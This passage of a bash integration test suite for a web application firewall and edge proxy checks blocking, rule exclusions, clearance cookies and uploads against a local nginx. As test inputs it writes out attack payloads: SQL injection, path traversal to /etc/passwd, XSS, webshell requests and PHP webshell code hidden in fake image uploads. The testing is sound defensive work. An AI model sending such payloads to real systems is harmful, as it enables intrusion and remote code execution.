        bad "native WAF: rules on a request that do not run: $wr_bad"
    fi
    check "native WAF: no question without an answer (no kind=waf_no_answer, no waf_request_error)" \
        bash -c "! grep -hE 'kind=waf_(no_answer|request_error|parity) ' '$R'/logs/*.log"
    # What cfm-edge makes of requests, through CFM's whole request
    # path: the code, and what the edge says it did (X-CFM-Action; there is no origin and no daemon here, so a request that
    # passes ends in a 502). As the last Lua had it.
    jd_u=http://example.com:9080
    jd_as=(-s --max-time 20 --interface 127.0.0.77 -H 'CF-Connecting-IP: 203.0.113.21' --resolve example.com:9080:127.0.0.1)
    jd_one() { curl -g "${jd_as[@]}" -o /dev/null -D - "$@" | tr -d '\r' | awk 'NR == 1 { c = $2 } tolower($1) == "x-cfm-action:" { a = $2 } END { printf "%s/%s ", c, a }' || true; }
    jd_all() { local u; for u in "$@"; do jd_one "$jd_u$u"; done; }
    jd_block='403/block '
    jd_got="$(jd_all /.env '/a?q=1%20union%20select%201,2' '/a?f=../../../../etc/passwd' /c99.php '/shell.php?cmd=id' '/a?f=php://filter/resource=a')"
    check "native WAF: the engine's blocks, through CFM's request path ($jd_got)" test "$jd_got" = "$jd_block$jd_block$jd_block$jd_block$jd_block$jd_block"
    jd_got="$(jd_all '/a?q=<script>alert(1)</script>' /adminer.php)"
    check "native WAF: its challenges ($jd_got)" grep -qE '^([0-9]+/challenge[a-z_]* ){2}$' <<<"$jd_got"
    jd_got="$(jd_all '/a?n=1' /)"
    check "native WAF: and who passes ($jd_got)" grep -qE '^([0-9]+/allow ){2}$' <<<"$jd_got"
    jd_got="$(jd_one -F "f=@$R/raw.php;filename=a.jpg" -F 'g=1' "$jd_u/wp-admin/admin-ajax.php")$(jd_one -d 'b=<?php eval($_POST[1]);' "$jd_u/index.php")"
    check "native WAF: an upload and a form ($jd_got)" test "$jd_got" = "$jd_block$jd_block"
    # A node with settings of its own, from the daemon's file and without a reload: a value that nobody knows costs itself alone, and the Lua goes by the same.
    jd_node() { # LINE...: the node's file with these of the WAF's
        local rows about
        rows="$(printf 's %s\n' 'cookie_refresh 1' 'cookie_life 3600' 'cadence 1' 'policies 1' 'site_cache 1' 'micro_cache 1'; printf 'w %s\n' on "$@"; echo "end $((7 + $#))")"
        about="$((++jd_seq)) $(date +%s)"
        printf 'CFMNODE1 %s %s\n%s\n' "$about" "$(printf '%s\n%s\n' "$about" "$rows" | openssl dgst -sha256 -r | cut -d' ' -f1)" "$rows" >"$R/lib/edge-node.policy.new"
        chmod 0644 "$R/lib/edge-node.policy.new"; mv "$R/lib/edge-node.policy.new" "$R/lib/edge-node.policy"
    }
    jd_seq=0
    jd_until() { # PATTERN PATH...: until it answers so, for the workers look at the file once a second
        local want="$1" _; shift
        for _ in $(seq 20); do jd_got="$(jd_all "$@")"; ! grep -qE "$want" <<<"$jd_got" || return 0; sleep 0.5; done; return 1
    }
    jd_node '104 logonly' '302 nonsense' 'body_scan_budget_urlencoded 16'
    check "native WAF: a node's own settings, without a reload" jd_until '^[0-9]+/logonly [0-9]+/challenge[a-z_]* 403/block $' /.env '/a?q=<script>alert(1)</script>' '/a?f=../../../../etc/passwd'
    check "native WAF: and those that nobody knows are said" bash -c "grep -hq \"of the WAF's settings NOT applied: 302\" '$R'/logs/*.log"
    jd_node 'enabled 0'
    check "native WAF: off" jd_until '^([0-9]+/allow ){2}$' /.env '/a?f=../../../../etc/passwd'
    jd_node
    check "native WAF: and on again" jd_until '^403/block 403/block $' /.env '/a?f=../../../../etc/passwd'
    rm -f "$R/lib/edge-node.policy"; "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5
    check "native WAF: a verdict on each of them" bash -c "cat '$R'/logs/*.log >/dev/null && ! grep -hE 'kind=waf_no_answer ' '$R'/logs/*.log"
fi

if [ -n "${H3:-}" ]; then
    # Every answer of the HTTPS server says it for a host on the list, whoever gave it; the others none, and none over HTTP.
    h3_ask() {   # <host> <path> [scheme and port]: an answer, and the headers of its name
        local at="${3:-https 9043}"
        curl -sk -o /dev/null -D - --max-time 10 --resolve "$1:${at#* }:127.0.0.1" "${at% *}://$1:${at#* }$2" | tr -d '\r' \
            | sed -nE '1s/^HTTP.* [1-5][0-9]{2} ?.*/answered/p; s/^[Aa]lt-[Ss]vc:/alt-svc:/p' | tr '\n' '|' || true
    }
    h3_says='answered|alt-svc: h3=":443"; ma=300|'
    for _ in $(seq 40); do [ "$(h3_ask example.com /)" != "$h3_says" ] || break; sleep 0.25; done
    h3_got=""; for u in / /a.css /__cfm_challenge /__cfm_nothing /cfm-admin; do h3_got="$h3_got$(h3_ask example.com "$u")"; done
    check "HTTP/3: each answer of a site on the list offers it, once ($h3_got)" test "$h3_got" = "$h3_says$h3_says$h3_says$h3_says$h3_says"
    check "HTTP/3: and one below a *." test "$(h3_ask a.h3.example.com /)" = "$h3_says"
    h3_got="$(h3_ask www.example.com /)$(h3_ask h3.example.com /)$(h3_ask example.com / "http 9080")"
    check "HTTP/3: no other host, and not over HTTP ($h3_got)" test "$h3_got" = "answered|answered|answered|"
    h3_put 2 "end 0"; sleep 2.5
    check "HTTP/3: taken back" test "$(h3_ask example.com /)" = "answered|"
fi

if [ -n "${WX:-}" ]; then
    wx_tok="$(head -c 32 /dev/urandom | od -An -tx1 | tr -d ' \n')"
    printf 'return "%s"\n' "$wx_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    wx_st=""
    for _ in $(seq 60); do
        wx_st="$(curl -s -m 5 -H "X-CFM-Token: $wx_tok" http://127.0.0.1:9080/cfm-admin/native-stats || true)"
        grep -q '"waf_excludes"' <<<"$wx_st" && break
        sleep 0.5
    done
    check "WAF excludes: loaded, each entry read" bash -c 'grep -o "\"waf_excludes\":{.*" <<<"$1" | grep -q "\"seq\":1\b" && grep -q "\"left_out\":0" <<<"$1" && grep -q "\"panics\":0" <<<"$1"' _ "$wx_st"
    wx_n() { curl -s -m 5 -H "X-CFM-Token: $wx_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"excludes_seen":{[^}]*}' | grep -oE "\"$1\":[0-9]+" | cut -d: -f2 || true; }
    # What cfm-edge says is what happens: 403 where the WAF refuses, anything else (no origin: 502) where it lets go.
    wx_hosts=(); for h in example.com www.example.com sub.example.com owner.example.com; do wx_hosts+=(--resolve "$h:9080:127.0.0.1"); done
    wx_ask() {   # <client> <host and path>...: refused, or goes on
        local ip="$1" u c; shift
        for u in "$@"; do
            c="$(curl -s -o /dev/null -w '%{http_code}' --max-time 20 --interface 127.0.0.77 -H "CF-Connecting-IP: $ip" "${wx_hosts[@]}" "http://$u" || true)"
            case "$c" in 403) printf 'refused ' ;; 502) printf 'on ' ;; *) printf '%s ' "$c" ;; esac
        done
    }
    wx_is() { local got; got="$(wx_ask "${@:3}")"; check "WAF excludes: $1 ($got)" test "$got" = "$2 "; }
    e=example.com:9080; ip=203.0.113.24
    wx_is "a rule that refuses, without one" refused $ip "$e/x/.env"
    wx_is "the whole WAF off on a path" "on on" $ip "$e/off/.env" "$e/off/a?q=1%20union%20select%201,2"
    wx_is "one rule off for one site and its www., the others not" "on on refused refused" $ip \
        "$e/excluded/.env" "www.$e/excluded/.env" "sub.$e/excluded/.env" "$e/excluded/a?q=1%20union%20select%201,2"
    if [ -n "${GEO:-}" ]; then
        wx_is "one for a country, from there" on 94.64.9.9 "$e/greeks/.env"
    fi
    wx_is "one for a country, from elsewhere" refused $ip "$e/greeks/.env"
    wx_is "a site owner's switch keeps the webshells out" "on refused" $ip "owner.$e/.env" "owner.$e/c99.php"
    wx_rules=2; [ -z "${GEO:-}" ] || wx_rules=3   # (the union select on /excluded/ is one of them)
    wx_got="all $(wx_n all) critical $(wx_n critical) rules $(wx_n rules) none $(wx_n none) failed $(wx_n failed)"
    check "WAF excludes: counted ($wx_got)" test "$wx_got" = "all 2 critical 2 rules $((wx_rules + 1)) none 0 failed 0"
    wx_put 2 "end 0"; sleep 2.5
    wx_is "taken back" "refused refused" $ip "$e/off/.env" "$e/excluded/.env"
    wx_put 3 "$wx_rows"; sleep 2.5; rm -f "$R/lib/waf-excludes.policy"; sleep 2.5
    wx_is "there again, and it stays when the file goes" "on refused" $ip "$e/off/.env" "$e/x/.env"
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 2
    wx_is "none at all: every rule runs" "refused refused" $ip "$e/off/.env" "owner.$e/.env"
    check "WAF excludes: and that is counted ($(wx_n none)) and said" \
        bash -c "[ '$(wx_n none)' = 2 ] && grep -q 'kind=waf_excludes_unknown ' '$R'/logs/error.log"
    # The list is back, and the workers have it. New ones have it from their first request on: not one is refused.
    wx_put 4 "$wx_rows"; sleep 2.5
    wx_is "back" "on" $ip "$e/off/.env"
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload
    wx_got=""; for _ in $(seq 60); do wx_got="$wx_got$(wx_ask $ip "$e/off/.env")"; done
    check "WAF excludes: a new worker has the list from its first request on" grep -qE '^(on ){60}$' <<<"$wx_got"
    # A rule that does another thing on a site (engine 24): only logged where it refuses, refused where it challenges.
    wx_put 5 "$(printf "e path logonly 0 1 1 0 0 /watched/\nr 104\ns example.com\ne path logonly 0 0 0 0 0 /quiet/\ne path block 0 1 0 0 0 /harder/\nr 302\nend 3")"; sleep 2.5
    wx_js="a?q=%3Cscript%3Ealert(1)%3C/script%3E"
    wx_is "a rule that only logs for one site" "on refused refused" $ip "$e/watched/.env" "sub.$e/watched/.env" "$e/watched/a?q=1%20union%20select%201,2"
    wx_is "all rules only log on a path" "on on" $ip "$e/quiet/.env" "$e/quiet/a?q=1%20union%20select%201,2"
    wx_got="$(wx_ask $ip "$e/x/$wx_js" "$e/harder/$wx_js")"
    check "WAF excludes: a rule that refuses on a path where it challenges elsewhere ($wx_got)" test "$wx_got" = "on refused "
    rm -f "$R/lib/lua/cfm_bridge_token.lua"
fi

# A form that waits for its sender to pass the challenge, and is then sent on (cfm.lua, store_post_resume and
# try_apply_post_resume): the site gets the address it was sent to, letters that nginx decodes among them.
cat >"$R/pr.conf" <<EOF
user nobody $NOBODY_GROUP;
pid $R/pr.pid;
error_log $R/logs/pr.log;
events {}
http {
    access_log off;
    client_body_temp_path $R/tmp-pr; proxy_temp_path $R/tmp-pr;
    lua_shared_dict kept 1m;
    init_by_lua_block {
        local src = assert(io.open("$CFM/configs/lua/cfm.lua")):read("*a")
        local function piece(name) return assert(src:match("\\n(local function " .. name .. "%(.-\\nend)\\n"), name) end
        local env = setmetatable({ SH = ngx.shared.kept, cjson = require "cjson.safe", lower = string.lower, log_ev = ngx.log, log_route = ngx.log,
            CFG = { post_resume_enable = true, post_resume_max_len = 65536, post_resume_small_len = 65536, post_resume_ttl_sec = 60 },
            ct_allows_resume = function() return true end }, { __index = _G })
        kept = setfenv(assert(loadstring(piece("build_resume_token") .. "\\n" .. piece("store_post_resume") .. "\\n" .. piece("try_apply_post_resume") ..
            "\\nreturn { put = store_post_resume, take = try_apply_post_resume }")), env)()
    }
    server {
        listen 127.0.0.1:9187;
        location / {
            set \$to http://127.0.0.1:9188;
            access_by_lua_block {
                if ngx.req.get_method() == "POST" then
                    local token, why = kept.put("a", "h", ngx.var.request_uri, "POST")
                    ngx.print(token or why); return ngx.exit(200)
                end
                if not kept.take("a", "h") then return ngx.exit(403) end
            }
            proxy_pass \$to;
        }
    }
    server { listen 127.0.0.1:9188; location / { return 200 "\$request_method \$request_uri"; } }
}
EOF
mkdir -p "$R/tmp-pr"; chmod 0777 "$R/tmp-pr"
if "$BIN" -p "$R" -c "$R/pr.conf"; then
    pr_got=""
    for u in '/post.php?a=1' '/%CE%B1%CE%B2/x%20y/?a=%CE%B1' '/%CE%B1' '/a%2525/+b?c' '/a//b/./c/../d?x=1'; do
        t="$(curl -s -m 5 --path-as-is --data 'a=1' "http://127.0.0.1:9187$u" || true)"
        case "$u" in *\?*) pr_u="$u&cfm_rt=$t" ;; *) pr_u="$u?cfm_rt=$t" ;; esac
        pr_got="$pr_got$(curl -s -m 5 --path-as-is "http://127.0.0.1:9187$pr_u" || true)|"
    done
    check "a kept form is sent on to its own address ($pr_got)" \
        test "$pr_got" = 'POST /post.php?a=1|POST /%CE%B1%CE%B2/x%20y/?a=%CE%B1|POST /%CE%B1|POST /a%2525/+b?c|POST /a/b/d?x=1|'
    sed 's/^/        /' "$R/logs/pr.log" | cut -c1-300 | tail -5
    "$BIN" -p "$R" -c "$R/pr.conf" -s stop || true
else
    bad "a kept form: its nginx did not start"
fi

if [ -n "${GEO:-}" ]; then
    # What the daemon asks (edge_health's native-geo): cfm_native_status_v1
    # through CFM's Lua, behind the bridge token
    geo_tok="$(head -c 32 /dev/urandom | od -An -tx1 | tr -d ' \n')"
    printf 'return "%s"\n' "$geo_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    for _ in $(seq 1 60); do
        geo_st="$(curl -s -m 5 -H "X-CFM-Token: $geo_tok" http://127.0.0.1:9080/cfm-admin/native-stats || true)"
        grep -q '"gen":[1-9]' <<<"$geo_st" && break
        sleep 0.2
    done
    cut -c1-300 <<<"  geo   $geo_st"
    check "native geo: CFM's Lua reports the table loaded (native-stats)" \
        bash -c 'grep -q "\"state\":\"shadow\"" <<<"$1" && grep -q "\"gen\":[1-9]" <<<"$1" && grep -q "\"trouble\":null" <<<"$1"' _ "$geo_st"
    check "native geo: the table decides (geo_decides)" \
        bash -c 'grep -o "\"geo_decides\":{[^}]*}" <<<"$1" | grep -q "\"by\":\"native\""' _ "$geo_st"
    check "native geo: and not without the token" \
        test "$(curl -s -m 5 -o /dev/null -w '%{http_code}' http://127.0.0.1:9080/cfm-admin/native-stats || true)" = 403
    # What the edge does now, by CFM's own location (NATIVE-STATUS.md); a CFM from before it has none
    if grep -qE '^[[:space:]]*cfm_stats;' "$CONF_SRC"; then
        st_get() { curl -s -m 5 -w ' %{http_code}' -H "X-CFM-Token: $1" 'http://127.0.0.1:9080/cfm-admin/edge-stats?doing' || true; }
        # (a request whose body does not come: it is there to be seen)
        (exec 9<>/dev/tcp/127.0.0.1/9080; printf 'POST /held?secret=1 HTTP/1.1\r\nHost: example.com\r\nContent-Length: 9\r\n\r\n' >&9; sleep 14) &
        st_held=$!
        for _ in $(seq 1 60); do
            st_now="$(st_get "$geo_tok")"
            [[ "$st_now" == *' 200' && "$st_now" == *'"path":"/held"'* ]] && break
            sleep 0.2
        done
        kill "$st_held" 2>/dev/null || true; wait "$st_held" 2>/dev/null || true
        cut -c1-300 <<<"  now   $st_now"
        check "edge stats: the connections, the workers, a request being answered, and not its query" \
            bash -c 'grep -q "\"conn\":{\"active\":[1-9]" <<<"$1" && grep -q "\"counted\":true" <<<"$1" && grep -q "\"pid\":[1-9]" <<<"$1" && grep -q "\"path\":\"/held\"" <<<"$1" && ! grep -q secret <<<"$1"' _ "$st_now"
        check "edge stats: not with another token" test "$(st_get x | tail -c 3)" = 403
        check "edge stats: nor for another client" \
            test "$(curl -s -m 5 -o /dev/null -w '%{http_code}' --interface 127.0.0.77 -H 'CF-Connecting-IP: 198.51.100.7' -H "X-CFM-Token: $geo_tok" http://127.0.0.1:9080/cfm-admin/edge-stats || true)" = 403
    else
        echo "  CFM's config has no cfm_stats: what the edge does now is not asked"
    fi
    rm -f "$R/lib/lua/cfm_bridge_token.lua"   # the rest runs without a bridge, as before
fi

if [ "$NGX_CFM" = 1 ]; then
    # A 64 KB upload with a webshell past the WAF's 32 KB window, through
    # CFM's whole request path (cfm.lua and the WAF read the body too): the
    # module must log its facts, whatever the request's answer is. To
    # /upload, CFM's `location /`, which buffers the body: there nginx reads
    # it all before it proxies. The PHP / admin and media locations stream it
    # (proxy_request_buffering off), so there the origin reads it, and with
    # no origin here the module rightly logs `partial=1 bytes=0`.
    { head -c 65536 /dev/zero | tr '\0' 'A'; printf '<?php system($_GET[c]); ?>'; } >"$R/shell.jpg"
    for p in 9080 9043; do
        curl -sk -o /dev/null --resolve example.com:$p:127.0.0.1 \
            -F "f=@$R/shell.jpg;filename=a.jpg;type=image/jpeg" \
            "$([ $p = 9043 ] && echo https || echo http)://example.com:$p/upload" || true
    done
    for _ in $(seq 1 50); do n="$(grep -c ' POST /upload .*php_tag' "$R/logs/body_facts.log" 2>/dev/null || true)"; [ "${n:-0}" -ge 2 ] && break; sleep 0.1; done
    sed 's/^/  facts /' "$R/logs/body_facts.log" 2>/dev/null | cut -c1-220
    check "ngx_cfm: facts on HTTP/1.1 through CFM's config (php_tag past 32 KB)" \
        grep -qE ' POST /upload .*F:f:\.jpg:.*php_tag.* us=[0-9]+$' "$R/logs/body_facts.log"
    check "ngx_cfm: facts on both listeners" \
        bash -c "[ \$(grep -c ' POST /upload .*php_tag' '$R/logs/body_facts.log') -ge 2 ]"
fi

# The clearance cookie (cfm_clear, NATIVE-CLEARANCE.md): one made here as CFM's daemon
# makes it goes through CFM's whole config, where only the module can check it and make the
# new one. A CFM that still has its own check fails here (no such counts).
if [ "$NGX_CFM" = 1 ]; then
    clr_tok="$(head -c 32 /dev/urandom | od -An -tx1 | tr -d ' \n')"
    printf 'return "%s"\n' "$clr_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    clr_exp=$(($(date +%s) + 600)); clr_ip=203.0.113.77
    clr_mac="$(printf '1|%s|%s|example.com|web|bm9uY2U' "$clr_exp" "$clr_ip" | openssl dgst -sha256 -hmac "$clr_tok" -r | cut -d' ' -f1)"
    clr_make() { printf '{"v":"1","exp":%s,"ip":"%s","host":"example.com","scope":"web","nonce":"bm9uY2U","hmac":"%s"}' "$clr_exp" "$1" "$2" \
        | base64 -w0 | tr '+/' '-_' | tr -d =; }
    clr_c="$(clr_make "$clr_ip" "$clr_mac")"
    clr_get() { curl -s -o /dev/null -D - --max-time 5 --interface 127.0.0.77 -H "CF-Connecting-IP: $clr_ip" -H "Cookie: cfm_clearance=$1" -H 'Host: example.com' http://127.0.0.1:9080/clr | grep -i '^set-cookie: cfm_clearance=' | sed 's/^[^=]*=//; s/;.*//' || true; }
    clr_ask() { clr_st="$(curl -s -m 5 -H "X-CFM-Token: $clr_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"clearance":{[^}]*}' || true)"; }
    clr_n() { grep -oE "\"$1\":[0-9]+" <<<"$clr_st" | cut -d: -f2 || true; }
    clr_new=""; clr_st=""
    for _ in $(seq 1 20); do
        clr_new="$(clr_get "$clr_c")"
        clr_ask
        [ -n "$clr_new" ] && grep -q '"made":[1-9]' <<<"$clr_st" && break
        sleep 0.2
    done
    # each worker reads the secret in its own time (cfm_bridge_cfg.lua keeps the last one, a
    # test's before this, for 10 s): by now one has it, after this all of them
    sleep 11
    clr_new="$(clr_get "$clr_c")"
    clr_ask; clr_bad0="$(clr_n bad_sig)"; clr_ok0="$(clr_n ok)"; clr_ip0="$(clr_n ip_mismatch)"
    # whole cookies, each wrong in one thing: its signature, and whose it is
    clr_dam="$(clr_get "$(clr_make "$clr_ip" "$(tr 0-9a-f 1-9a-f0 <<<"$clr_mac")")")"
    clr_other="$(clr_get "$(clr_make 203.0.113.78 "$clr_mac")")"
    clr_again="$(clr_get "${clr_new:-none}")"
    clr_ask; echo "  clr   ${clr_st:-no clearance}"
    # an older base64 reads a token, which has no padding, and says it failed
    clr_raw="$(tr -- -_ +/ <<<"$clr_new" | base64 -d 2>/dev/null || true)"
    check "clearance: the module is there" grep -q '"available":true' <<<"$clr_st"
    check "clearance: the daemon's cookie passes, and gets a new one" test -n "$clr_new" -a "$clr_new" != "$clr_c"
    check "clearance: the new one is the module's" \
        grep -qE '^\{"v":"1","exp":[0-9]+,"ip":"203\.0\.113\.77","host":"example\.com","scope":"web","nonce":"[A-Za-z0-9_-]{22}","' <<<"$clr_raw"
    check "clearance: and passes too" test -n "$clr_again" -a "$(clr_n ok)" = "$((${clr_ok0:-0} + 1))"
    check "clearance: one with another signature is read, and does not" test -z "$clr_dam" -a "$(clr_n bad_sig)" = "$((${clr_bad0:-0} + 1))"
    check "clearance: nor another visitor's" test -z "$clr_other" -a "$(clr_n ip_mismatch)" = "$((${clr_ip0:-0} + 1))"
    check "clearance: none was asked for and not made" test "$(clr_n not_made)" = 0

    # A site that deletes the cookies it does not know (cfm_clear_guard, C5): an origin of
    # our own for a moment, whose answer through both of CFM's web servers must keep the
    # site's cookie and lose the challenge's, and the one the edge renews must stay.
    mkdir -p "$R/origin/logs"
    cat >"$R/origin/nginx.conf" <<EOF
user nobody $NOBODY_GROUP;
pid $R/origin/nginx.pid;
error_log $R/origin/error.log;
events {}
http {
    access_log off;
    server {
        listen 127.0.0.1:80;
        listen 127.0.0.1:443 ssl;
        ssl_certificate $R/lib/certs/selfsigned/fullchain.pem;
        ssl_certificate_key $R/lib/certs/selfsigned/privkey.pem;
        add_header Set-Cookie "PHPSESSID=1; path=/";
        add_header Set-Cookie "cfm_clearance=deleted; Max-Age=0";
        add_header Set-Cookie "CFM_OK=; Max-Age=0";
        location / { return 200 "site\n"; }
    }
}
EOF
    if "$BIN" -p "$R/origin/" -c "$R/origin/nginx.conf" 2>"$R/origin/start.log"; then
        gd_get() { curl -sk -o /dev/null -D - --max-time 5 --resolve "example.com:$1:127.0.0.1" "$2://example.com:$1/clr" "${@:3}" | tr -d '\r' | grep -i '^set-cookie:' | sed 's/^[^:]*: *//' || true; }
        gd_http="$(gd_get 9080 http)"; gd_https="$(gd_get 9043 https)"
        gd_mine="$(gd_get 9080 http --interface 127.0.0.77 -H "CF-Connecting-IP: $clr_ip" -H "Cookie: cfm_clearance=$clr_c")"
        "$BIN" -p "$R/origin/" -c "$R/origin/nginx.conf" -s quit 2>/dev/null || true
        clr_ask
    else
        sed 's/^/        /' "$R/origin/start.log"; gd_http="no origin"; gd_https=""; gd_mine=""
    fi
    check "clearance guard: a site cannot delete the challenge's cookies (HTTP)" test "$gd_http" = "PHPSESSID=1; path=/"
    check "clearance guard: nor over HTTPS" test "$gd_https" = "PHPSESSID=1; path=/"
    check "clearance guard: the renewed clearance stays" \
        bash -c '[ "$(grep -c "" <<<"$1")" = 2 ] && grep -q "^PHPSESSID=1; path=/$" <<<"$1" && grep -q "^cfm_clearance=[A-Za-z0-9_-]\{100,\}; Path=/; " <<<"$1"' _ "$gd_mine"
    check "clearance guard: it is on (native-stats)" \
        bash -c 'grep -q "\"clear\":{\"guard\":true}" <<<"$1"' _ "$(curl -s -m 5 -H "X-CFM-Token: $clr_tok" http://127.0.0.1:9080/cfm-admin/native-stats || true)"
    rm -f "$R/lib/lua/cfm_bridge_token.lua"
fi

# An upload through CFM's whole request path is handed to the daemon by cfm-edge, small (in memory) and large (nginx's own
# file), on HTTP/1.1 and h2, whole, with what the WAF made of it; a site that is off has none.
if [ -n "$UP" ]; then
    touch "$UP.conf"   # one older than 3 minutes says nothing
    # (nothing random: 4 MB of random base64 hold a word of the WAF's now and then)
    seq 1000 | tr '\n' ' ' >"$R/small.txt"; seq 600000 | tr '\n' ' ' >"$R/large.txt"
    up_line() { tr -d '\r' <"$1" | awk 'length > 3000' | sha256sum; }
    for f in small large; do for v in "--http1.1 http://example.com:9080/up" "--http2 https://example.com:9043/up"; do
        # shellcheck disable=SC2086
        curl -sk -o /dev/null --max-time 10 --interface 127.0.0.77 -H 'CF-Connecting-IP: 203.0.113.9' --resolve example.com:9080:127.0.0.1 --resolve example.com:9043:127.0.0.1 -F a=b -F "f=@$R/$f.txt" ${v% *} "${v##* }" || true
    done; done
    curl -s -o /dev/null --max-time 10 --interface 127.0.0.77 -H 'CF-Connecting-IP: 203.0.113.9' -H 'Host: off.example.com' -F "f=@$R/small.txt" http://127.0.0.1:9080/up || true
    up_n="$(find "$UP" -name '*.note' | wc -l)"; up_ok=0
    for f in "$UP"/*.note; do
        grep -q '^{"ip":"203.0.113.9","host":"example.com","uri":"/up","method":"POST","filename":"\(small\|large\).txt","waf":"' "$f" || continue
        for b in small large; do
            if grep -q "\"$b.txt\"" "$f" && [ "$(up_line "${f%.note}.body")" = "$(up_line "$R/$b.txt")" ]; then up_ok=$((up_ok + 1)); fi
        done
    done
    check "uploads: cfm-edge hands them over, whole ($up_n notes, $up_ok right, of 4)" test "$up_n $up_ok" = "4 4"
    [ "$up_ok" = 4 ] || { cat "$UP"/*.note; echo; ls -la "$UP"; } 2>/dev/null | sed 's/^/        /'
    check "uploads: and none of a site that is off" bash -c '! grep -q off.example.com "$1"/*.note' _ "$UP"
fi

# The edge tables: a client behind the trusted proxy that the file bans is
# refused, on both listeners, and nobody else; then with the spare alone, and with
# no file at all.
if [ -n "${TAB:-}" ]; then
    tab_tok="edge-tables-check-of-this-run-only-0123456789"
    printf 'return "%s"\n' "$tab_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    tab_get() { curl -sk -o /dev/null -w '%{http_code}' --max-time 5 --interface 127.0.0.77 -H "CF-Connecting-IP: $2" -H 'Host: example.com' "$1://127.0.0.1:$3/" || true; }
    tab_banned() { echo "$(tab_get http 203.0.113.10 9080)$(tab_get https 203.0.113.10 9043)$(tab_get https 2001:db8::77 9043)"; }
    tab_http="$(tab_get http 203.0.113.11 9080)"; tab_https="$(tab_get https 203.0.113.11 9043)"
    tab_ban="$(tab_banned)"; tab_want=110
    # (a worker keeps the token before this one for up to 10 s)
    for _ in $(seq 30); do
        tab_st="$(curl -s -m 5 -H "X-CFM-Token: $tab_tok" http://127.0.0.1:9080/cfm-admin/native-stats || true)"
        grep -q '"tables"' <<<"$tab_st" && break
        sleep 0.5
    done
    echo "  $(grep -o '"tables[a-z_]*":{[^{}]*\({[^{}]*}[^{}]*\)*}' <<<"$tab_st" | tr '\n' ' ')"
    check "edge tables: cfm-edge has CFM's file (native-stats)" \
        bash -c 'grep -q "\"tables\":{" <<<"$1" && grep -q "\"seq\":7[,}]" <<<"$1"' _ "$tab_st"
    check "edge tables: a client the file bans is refused, on both listeners, by its address and by its /64" test "$tab_ban" = 403403403
    check "edge tables: and nobody else ($tab_http $tab_https)" \
        bash -c '[ "$1" = "$2" ] && [ "$2" != 403 ] && [ "$2" != 000 ]' _ "$tab_http" "$tab_https"
    # A static file (cfm_flow, NATIVE-FLOW.md; an older CFM asks its Lua there): the same bans, by cfm-edge itself; and what is no
    # read goes through cfm.lua, which says so in a header.
    if grep -qE '^[[:space:]]*cfm_flow[[:space:]]+static[[:space:]]+@cfm_static_write;' "$R/conf/nginx.conf"; then
        fl_get() { curl -sk -o /dev/null -D - --max-time 5 --interface 127.0.0.77 -H "CF-Connecting-IP: $1" -H 'Host: example.com' "${@:3}" "$2/a/style.css" | tr -d '\r' | grep -icE '^(HTTP/[0-9.]+ 403|cache-control: private, no-store$|x-cfm-edge-ban: 1$|x-cfm-action:)' || true; }
        fl_got=""
        for u in http://127.0.0.1:9080 https://127.0.0.1:9043; do
            fl_got="$fl_got $(fl_get 203.0.113.10 "$u") $(fl_get 2001:db8::77 "$u") $(fl_get 203.0.113.11 "$u") $(fl_get 203.0.113.11 "$u" -d a=1)"
        done
        check "static files: a banned client gets cfm-edge's refusal, another the file, a POST goes through cfm.lua ($fl_got)" test "$fl_got" = " 4 4 0 1 4 4 0 1"
        fl_st="$(curl -s -m 5 -H "X-CFM-Token: $tab_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"flow":{[^}]*}' | grep -oE '"(failed|refused|static|would_refuse|writes)":(true|false|[0-9]+)' | sort | tr -d '"\n' || true)"
        check "static files: counted ($fl_st)" test "$fl_st" = failed:0refused:4static:truewould_refuse:0writes:2
    fi
    # the addresses, which cfm-edge alone answers for (in a CFM from before that, cfm_selfip.lua does); and a rule
    # that throttles is counted by cfm-edge
    if grep -qE '^[[:space:]]*cfm_throttle[[:space:]]+on;' "$R/conf/nginx.conf"; then
        check "edge tables: the clients left alone and the trusted proxies are in it" \
            bash -c 'grep -q "\"alone\":10[,}]" <<<"$1" && grep -q "\"proxies\":2[,}]" <<<"$1" && grep -q "\"throttle\":{\"lost\":0}" <<<"$1"' _ "$tab_st"
        check "edge tables: the Lua knows that cfm-edge answers for addresses" grep -q '"addr":true' <<<"$tab_st"
        if [ ! -e "$R/lib/lua/cfm_selfip.lua" ]; then
            tab_alone() { curl -sk -o /dev/null -D - --max-time 5 --interface 127.0.0.77 -H "CF-Connecting-IP: $1" -H 'Host: example.com' https://127.0.0.1:9043/ | tr -d '\r' | grep -ic '^x-cfm-bypass: self_ip$' || true; }
            tab_left="$(tab_alone 10.9.9.9)$(tab_alone 2001:db8:1:ffff::1)$(tab_alone 203.0.113.11)"
            check "edge tables: the main flow leaves IGNORE_NETS' clients alone, and no other ($tab_left)" test "$tab_left" = "$tab_want"
        fi
    fi
    check "edge tables: counted" bash -c 'grep -o "\"ban\":{[^}]*}" <<<"$1" | grep -q "\"yes\":3[,}]"' _ "$tab_st"
    rm -f "$R/lib/edge-tables.bin"; tab_at "$(date +%s)" "$R/spare/edge-tables.bin"
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5
    check "edge tables: from the spare alone" test "$(tab_banned)" = 403403403
    rm -f "$R/spare/edge-tables.bin"
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5
    check "edge tables: no file, nobody refused" test "$(tab_get https 203.0.113.10 9043)" = "$tab_https"
    rm -f "$R/lib/lua/cfm_bridge_token.lua"
fi

# The first steps of a request (cfm_flow front, NATIVE-FLOW.md step 2), through CFM's real configuration, by three hosts that differ in
# one thing: cfm.lua alone, cfm.lua compared with cfm-edge, cfm-edge itself. All three answer the same, and the comparison finds no
